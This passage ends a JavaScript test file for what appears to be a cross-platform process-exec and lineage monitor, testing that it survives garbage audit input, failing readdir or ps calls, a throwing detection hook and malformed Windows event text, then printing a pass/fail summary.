  assert(execEvents(h).length === 0, "resilience: garbage audit input yields no events, no throw");

  // readdir throwing (permission) -> poll is a no-op, not a crash.
  const h2 = makeProcTree({ platform: "linux", auditctlAvailable: false });
  h2.pt.start();
  let threw = false;
  try { h2.pt.poll(); h2.pt.poll(); } catch { threw = true; }
  assert(!threw, "resilience: readdir failure in poll does not throw");

  // ps exec throwing -> pollPs is a no-op.
  const h3 = makeProcTree({ platform: "darwin", execThrows: { "ps ": "boom" } });
  h3.pt.start();
  let threw3 = false;
  try { h3.pt.poll(); } catch { threw3 = true; }
  assert(!threw3, "resilience: ps failure does not throw");

  // evalProcess throwing -> the exec event still emits; the detection is isolated.
  const h4 = makeProcTree({ platform: "win32", evalProcess: () => { throw new Error("predetect boom"); } });
  h4.pt.handleWindowsEvent("Event ID: 4688\n  New Process Name: C:\\a.exe\n  New Process ID: 0x1\n  Creator Process Name: C:\\p.exe\n  Creator Process ID: 0x2\n  Account Name: x");
  assert(execEvents(h4).length === 1, "resilience: exec event survives a throwing evalProcess");
  assert(detections(h4).length === 0, "resilience: throwing predetect yields no detection, no crash");

  // Malformed Windows block -> handled, no event, no throw.
  const h5 = makeProcTree({ platform: "win32" });
  h5.pt.handleWindowsEvent("totally unrelated text");
  assert(execEvents(h5).length === 0, "resilience: unrelated Windows text yields no event");
}

// ── Summary ────────────────────────────────────────────────────────────────────
console.log("\n═══════════════════════════════════════════════════════════════");
console.log(`  Results: ${passed} passed, ${failed} failed`);
console.log("═══════════════════════════════════════════════════════════════");
if (failures.length > 0) {
  console.log("\nFailed assertions:");
  failures.forEach((f) => console.log(`  ❌ ${f}`));
  process.exit(1);
}
console.log("\n✅ All agent process-exec / lineage tests passed!");
process.exit(0);
